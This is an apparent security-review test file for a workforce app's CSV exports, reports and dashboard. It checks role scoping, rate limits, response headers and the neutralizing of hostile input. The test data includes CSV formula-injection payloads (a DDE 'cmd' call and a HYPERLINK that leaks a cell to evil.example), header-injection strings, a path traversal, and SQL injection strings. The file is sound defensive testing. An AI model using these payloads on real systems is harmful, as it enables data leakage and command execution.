import { beforeEach, describe, expect, it } from 'vitest';
import { resetRateLimiters } from '../../src/common/middleware/rate-limit';
import { escapeCsvCell, toCsv } from '../../src/modules/reports/csv';
import { ApiClient, loginAs, type ErrorBody } from '../helpers/api';
import { auditRows, prisma, truncateAllTables } from '../helpers/db';
import { createCamera, createOrganization, createSite, createUserWithRole } from '../helpers/factories';
import {
  assignShift,
  at,
  createShift,
  createWorker,
  recordSession,
  setClock,
  useControlledClock,
} from '../helpers/factories.workforce';

/**
 * Security review (fork B) — reports, dashboard and CSV export: authorization identical to the
 * lists, bounded cost, rate limit, formula injection, response headers.
 *
 * `it(...)`      positive controls (pass against the reviewed code).
 * `finding(...)` asserts the SECURE behaviour for a defect found in the review. Skipped by
 *                default; run with SECURITY_FINDINGS=1 to see it fail until the source is fixed
 *                (docs/ops/SECURITY-REVIEW.md, B-nn).
 *
 * tests/setup/setup.ts only resets the database for tests/integration/**, so this file does it.
 */
const finding = process.env.SECURITY_FINDINGS === '1' ? it : it.skip;

useControlledClock();

beforeEach(async () => {
  await truncateAllTables();
  await resetRateLimiters();
});

const errorOf = (response: { body: unknown }) => (response.body as ErrorBody).error;
const dataOf = <T>(response: { body: unknown }) => (response.body as { data: T }).data;
const MONDAY = '2026-11-30';
const EXPORTS = '/api/v1/reports/exports';
const mondayFilters = { from: MONDAY, to: MONDAY };

/** Minimal RFC 4180 parser (quoted cells, doubled quotes, CRLF) for asserting on exports. */
function parseCsv(text: string): string[][] {
  const rows: string[][] = [];
  let row: string[] = [];
  let cell = '';
  let quoted = false;
  const body = text.replace(/^\uFEFF/, '');
  for (let index = 0; index < body.length; index += 1) {
    const char = body.charAt(index);
    if (quoted) {
      if (char === '"' && body.charAt(index + 1) === '"') {
        cell += '"';
        index += 1;
      } else if (char === '"') quoted = false;
      else cell += char;
    } else if (char === '"') quoted = true;
    else if (char === ',') {
      row.push(cell);
      cell = '';
    } else if (char === '\r' && body.charAt(index + 1) === '\n') {
      row.push(cell);
      rows.push(row);
      row = [];
      cell = '';
      index += 1;
    } else cell += char;
  }
  if (cell !== '' || row.length > 0) rows.push([...row, cell]);
  return rows;
}

const FORMULA_START = /^[=+\-@\t\r]/;

async function world() {
  const org = await createOrganization({ timezone: 'Asia/Kolkata' });
  const a = org.organization.id;
  const site = await createSite(a);
  const otherSite = await createSite(a);
  const shift = await createShift(a);
  const admin = await createUserWithRole(org, 'ADMIN');
  const auditor = await createUserWithRole(org, 'AUDITOR');
  const manager = await createWorker(org, { role: 'MANAGER', site, shift, lastName: 'Manager' });
  const report = await createWorker(org, { site, shift, managerId: manager.employee.id, lastName: 'Report' });
  const outsider = await createWorker(org, { site: otherSite, shift, lastName: 'Outsider' });
  const operator = await createUserWithRole(org, 'SECURITY_OPERATOR', { siteId: site.id });
  await createCamera(a, site.id);
  await recordSession(report.employee, at(`${MONDAY} 09:00`), at(`${MONDAY} 18:00`));
  await recordSession(outsider.employee, at(`${MONDAY} 09:30`), at(`${MONDAY} 18:00`));
  setClock('2026-12-02 12:00');
  return { org, a, site, otherSite, shift, admin, auditor, manager, report, outsider, operator };
}

describe('CSV rendering neutralizes spreadsheet formulas', () => {
  it('prefixes every cell that a spreadsheet would evaluate and quotes per RFC 4180', () => {
    for (const payload of [
      '=HYPERLINK("http://evil.example","x")',
      '+1+1',
      '-2+3',
      '@SUM(A1:A9)',
      '\t=1+1',
      '\r=1+1',
      "=cmd|' /C calc'!A0",
    ]) {
      const cell = escapeCsvCell(payload);
      const [[parsed]] = parseCsv(`${cell}\r\n`) as [[string]];
      expect(parsed, payload).toBe(`'${payload}`);
      expect(FORMULA_START.test(parsed), payload).toBe(false);
    }
    // Delimiters, quotes and line breaks cannot break out of a cell.
    const tricky = ['a,b', 'say "hi"', 'line1\r\nline2', 'x",=1+1,"y'];
    const [header, row] = parseCsv(toCsv(['c1', 'c2', 'c3', 'c4'], [tricky]));
    expect(header).toEqual(['c1', 'c2', 'c3', 'c4']);
    expect(row).toEqual(tricky);
    // Numbers are data, not text: they are written unchanged.
    expect(escapeCsvCell(-5)).toBe('-5');
    expect(escapeCsvCell(null)).toBe('');
  });

  it('keeps hostile names created through the API inert in both workforce exports', async () => {
    const w = await world();
    const admin = await loginAs(w.admin);
    const department = await admin.post('/api/v1/departments', { name: '@SUM(1+1)*cmd' }).expect(201);
    const hostileShift = await admin
      .post('/api/v1/shifts', {
        name: "+cmd|' /C calc'!A0",
        startLocalTime: '09:00',
        endLocalTime: '18:00',
        workDays: [1, 2, 3, 4, 5],
      })
      .expect(201);
    const created = await admin
      .post('/api/v1/employees', {
        employeeCode: '-1.1',
        firstName: '=HYPERLINK("http://evil.example/?x="&A1,"open")',
        lastName: '+1,"x"',
        departmentId: dataOf<{ id: string }>(department).id,
      })
      .expect(201);
    const employeeId = dataOf<{ id: string }>(created).id;
    await assignShift(
      { id: employeeId, organizationId: w.a },
      { id: dataOf<{ id: string }>(hostileShift).id },
      '2026-01-01',
    );
    // Monday's session of the hostile employee (the engine takes explicit instants).
    await recordSession(
      { id: employeeId, organizationId: w.a, userId: null },
      at(`${MONDAY} 09:00`),
      at(`${MONDAY} 18:00`),
    );

    for (const reportName of ['attendance', 'working-hours'] as const) {
      const exported = await admin
        .post(EXPORTS, { report: reportName, filters: { ...mondayFilters, employeeId } })
        .expect(200);
      const rows = parseCsv(exported.text);
      expect(rows.length, reportName).toBe(2); // header + the hostile employee
      const cells = rows[1] as string[];
      expect(cells.length, reportName).toBe((rows[0] as string[]).length); // nothing broke out of its cell
      expect(
        cells.some((cell) => cell.includes('HYPERLINK')),
        reportName,
      ).toBe(true);
      for (const cell of cells) expect(FORMULA_START.test(cell), `${reportName}: ${cell}`).toBe(false);
    }
  });
});

describe('export authorization, headers, limits and audit', () => {
  it('requires reports:export and applies the same data scope as the JSON reports', async () => {
    const w = await world();
    const body = { report: 'attendance', filters: mondayFilters };

    // AUDITOR: reports:view (organization-wide) but no reports:export.
    const auditor = await loginAs(w.auditor);
    await auditor.get(`/api/v1/reports/attendance?from=${MONDAY}&to=${MONDAY}`).expect(200);
    const refused = await auditor.post(EXPORTS, body);
    expect(refused.status).toBe(403);
    expect(errorOf(refused).code).toBe('FORBIDDEN');
    // EMPLOYEE and the site operator hold neither permission.
    await (await loginAs(w.report.user)).post(EXPORTS, body).expect(403);
    await (await loginAs(w.operator)).post(EXPORTS, body).expect(403);
    // No session at all (valid CSRF pair, so the request reaches authentication).
    const anonymous = new ApiClient();
    await anonymous.fetchCsrf();
    expect((await anonymous.post(EXPORTS, body)).status).toBe(401);

    // MANAGER (TEAM): the export contains exactly the employees of the JSON report.
    const manager = await loginAs(w.manager.user);
    const json = await manager
      .get(`/api/v1/reports/attendance?from=${MONDAY}&to=${MONDAY}&pageSize=100`)
      .expect(200);
    const reportedCodes = dataOf<Array<{ employeeCode: string }>>(json)
      .map((row) => row.employeeCode)
      .sort();
    const exported = await manager.post(EXPORTS, body).expect(200);
    const exportedCodes = parseCsv(exported.text)
      .slice(1)
      .map((row) => row[1] as string)
      .sort();
    expect(exportedCodes).toEqual(reportedCodes);
    expect(exportedCodes).toContain(w.report.employee.employeeCode);
    expect(exportedCodes).not.toContain(w.outsider.employee.employeeCode);
    // A filter cannot widen the scope.
    const widened = await manager
      .post(EXPORTS, {
        report: 'attendance',
        filters: { ...mondayFilters, employeeId: w.outsider.employee.id },
      })
      .expect(200);
    expect(parseCsv(widened.text)).toHaveLength(1);
    const widenedSite = await manager
      .post(EXPORTS, { report: 'working-hours', filters: { ...mondayFilters, siteId: w.otherSite.id } })
      .expect(200);
    expect(parseCsv(widenedSite.text)).toHaveLength(1);

    // The camera-health export additionally needs cameras:read (as the JSON report does).
    await manager.get(`/api/v1/reports/camera-health?from=${MONDAY}&to=${MONDAY}`).expect(403);
    await manager.post(EXPORTS, { report: 'camera-health', filters: mondayFilters }).expect(403);
    const admin = await loginAs(w.admin);
    await admin.post(EXPORTS, { report: 'camera-health', filters: mondayFilters }).expect(200);
  });

  it('answers with a fixed, safe filename and content type, and audits every export', async () => {
    const w = await world();
    const admin = await loginAs(w.admin);
    const exported = await admin
      .post(EXPORTS, { report: 'attendance', filters: { from: `${MONDAY}T10:00:00+05:30`, to: MONDAY } })
      .expect(200);
    expect(exported.headers['content-type']).toBe('text/csv; charset=utf-8');
    expect(exported.headers['content-disposition']).toBe(
      `attachment; filename="attendance_${MONDAY}_${MONDAY}.csv"`,
    );
    expect(exported.headers['x-content-type-options']).toBe('nosniff');
    expect(exported.text.charCodeAt(0)).toBe(0xfeff);

    // The report name is an enum and dates are normalized: nothing caller-controlled reaches the header.
    for (const body of [
      { report: 'attendance"\r\nX-Injected: 1', filters: mondayFilters },
      { report: 'attendance', filters: { from: `${MONDAY}"\r\nX-Injected: 1`, to: MONDAY } },
      { report: '../../etc/passwd', filters: mondayFilters },
    ]) {
      const response = await admin.post(EXPORTS, body);
      expect(response.status).toBe(400);
      expect(response.headers['x-injected']).toBeUndefined();
      expect(response.headers['content-disposition']).toBeUndefined();
    }

    const audits = await auditRows(w.a, 'report.exported');
    expect(audits).toHaveLength(1);
    expect(audits[0]).toMatchObject({
      actorUserId: w.admin.id,
      entityType: 'report',
      entityId: 'attendance',
    });
    expect(audits[0]?.metadata).toMatchObject({
      report: 'attendance',
      rowCount: parseCsv(exported.text).length - 1,
    });
    expect(parseCsv(exported.text).length).toBeGreaterThan(1);
  });

  it('bounds the cost of a report: required range, at most 92 days, page size at most 100', async () => {
    const w = await world();
    const admin = await loginAs(w.admin);
    const tooLong = 'from=2026-08-01&to=2026-11-30'; // 122 days
    for (const path of [
      '/api/v1/reports/attendance',
      '/api/v1/reports/working-hours',
      '/api/v1/reports/camera-health',
    ]) {
      expect((await admin.get(path)).status, `${path} without a range`).toBe(400);
      expect((await admin.get(`${path}?from=${MONDAY}`)).status, `${path} without "to"`).toBe(400);
      expect((await admin.get(`${path}?${tooLong}`)).status, `${path} over 92 days`).toBe(400);
      expect((await admin.get(`${path}?from=${MONDAY}&to=2026-11-29`)).status, `${path} reversed`).toBe(400);
      expect(
        (await admin.get(`${path}?from=${MONDAY}&to=${MONDAY}&pageSize=101`)).status,
        `${path} pageSize`,
      ).toBe(400);
      expect((await admin.get(`${path}?from=${MONDAY}&to=${MONDAY}&pageSize=100`)).status, path).toBe(200);
    }
    for (const reportName of ['attendance', 'working-hours', 'camera-health']) {
      const response = await admin.post(EXPORTS, {
        report: reportName,
        filters: { from: '2026-08-01', to: MONDAY },
      });
      expect(response.status, `${reportName} export over 92 days`).toBe(400);
    }
    for (const path of [
      '/api/v1/attendance',
      '/api/v1/employees',
      '/api/v1/attendance/corrections?scope=review',
    ]) {
      const separator = path.includes('?') ? '&' : '?';
      expect((await admin.get(`${path}${separator}pageSize=101`)).status, path).toBe(400);
      expect((await admin.get(`${path}${separator}pageSize=0`)).status, path).toBe(400);
    }
    // Sort fields are an allowlist (they are never interpolated into SQL).
    for (const sort of [
      'passwordHash:asc',
      'employee.userId:asc',
      'localWorkDate;DROP TABLE users:asc',
      'localWorkDate:sideways',
    ]) {
      const response = await admin.get(`/api/v1/attendance?sort=${encodeURIComponent(sort)}`);
      expect(response.status, sort).toBe(400);
    }
    // SQL metacharacters in search and filters are data.
    const search = await admin.get(`/api/v1/attendance?q=${encodeURIComponent("' OR '1'='1")}`).expect(200);
    expect((search.body as { meta: { total: number } }).meta.total).toBe(0);
    expect(
      (await admin.get(`/api/v1/reports/attendance?from=${MONDAY}&to=${MONDAY}&employeeId=1%20OR%201=1`))
        .status,
    ).toBe(400);
    expect(
      (await admin.get(`/api/v1/reports/attendance?from=${MONDAY}&to=${MONDAY}&status=ABSENT'%20OR%20TRUE--`))
        .status,
    ).toBe(400);
    expect(await prisma.user.count()).toBeGreaterThan(0); // and nothing was dropped
  });

  it('rate-limits exports per user (10 per minute) without affecting other users', async () => {
    const w = await world();
    const admin = await loginAs(w.admin);
    const manager = await loginAs(w.manager.user);
    const body = { report: 'working-hours', filters: mondayFilters };

    for (let attempt = 1; attempt <= 10; attempt += 1) {
      expect((await admin.post(EXPORTS, body)).status, `export ${attempt}`).toBe(200);
    }
    const limited = await admin.post(EXPORTS, body);
    expect(limited.status).toBe(429);
    expect(errorOf(limited).code).toBe('RATE_LIMITED');
    expect(Number(limited.headers['retry-after'])).toBeGreaterThan(0);
    // Invalid bodies count as well (the limiter runs before validation)…
    expect((await admin.post(EXPORTS, { report: 'nope' })).status).toBe(429);
    // …and the limit is per user.
    await manager.post(EXPORTS, body).expect(200);
    expect(await auditRows(w.a, 'report.exported')).toHaveLength(11);
  });

  it('scopes every dashboard section by its own permission', async () => {
    const w = await world();
    const path = `/api/v1/dashboard/summary?date=${MONDAY}`;
    type Summary = {
      attendance: { present: number; activeEmployees: number } | null;
      trend: unknown[] | null;
      exceptions: Array<{ employeeId: string }> | null;
      cameras: { total: number } | null;
      pendingCorrections: number | null;
      recentActivity: unknown[] | null;
    };

    const admin = dataOf<Summary>(await (await loginAs(w.admin)).get(path).expect(200));
    expect(admin.attendance).toMatchObject({ present: 2, activeEmployees: 3 });
    expect(admin.cameras?.total).toBe(1);
    expect(admin.recentActivity).not.toBeNull();

    const manager = dataOf<Summary>(await (await loginAs(w.manager.user)).get(path).expect(200));
    expect(manager.attendance).toMatchObject({ present: 1, activeEmployees: 2 });
    expect(manager.exceptions?.map((item) => item.employeeId)).not.toContain(w.outsider.employee.id);
    expect(manager.cameras).toBeNull();
    expect(manager.recentActivity).toBeNull();

    // Site-limited operator: cameras of the site only, no workforce numbers at all.
    const operator = dataOf<Summary>(await (await loginAs(w.operator)).get(path).expect(200));
    expect(operator.attendance).toBeNull();
    expect(operator.trend).toBeNull();
    expect(operator.exceptions).toBeNull();
    expect(operator.pendingCorrections).toBeNull();
    expect(operator.recentActivity).toBeNull();
    expect(operator.cameras?.total).toBe(1);
  });

  finding(
    'B-03 an out-of-range calendar date is a validation error (400), never a server error',
    async () => {
      const w = await world();
      const admin = await loginAs(w.admin);
      const worker = await loginAs(w.report.user);
      const statuses: Record<string, number> = {};
      for (const path of [
        '/api/v1/reports/attendance?from=0000-01-01&to=0000-01-02',
        '/api/v1/reports/working-hours?from=0000-01-01&to=0000-01-02',
        '/api/v1/dashboard/summary?date=0000-01-01',
        '/api/v1/dashboard/summary?date=0001-01-01',
      ]) {
        statuses[path] = (await admin.get(path)).status;
      }
      statuses['POST /attendance/corrections (year 0000)'] = (
        await worker.post('/api/v1/attendance/corrections', {
          localWorkDate: '0000-01-01',
          change: { type: 'ADD_SESSION', startedAt: '0000-01-01T03:00:00Z', endedAt: '0000-01-01T09:00:00Z' },
          reason: 'Out of range date',
        })
      ).status;
      statuses['POST /reports/exports (year 0000)'] = (
        await admin.post(EXPORTS, { report: 'attendance', filters: { from: '0000-01-01', to: '0000-01-02' } })
      ).status;
      expect(Object.entries(statuses).filter(([, status]) => status >= 500)).toEqual([]);
    },
  );
});
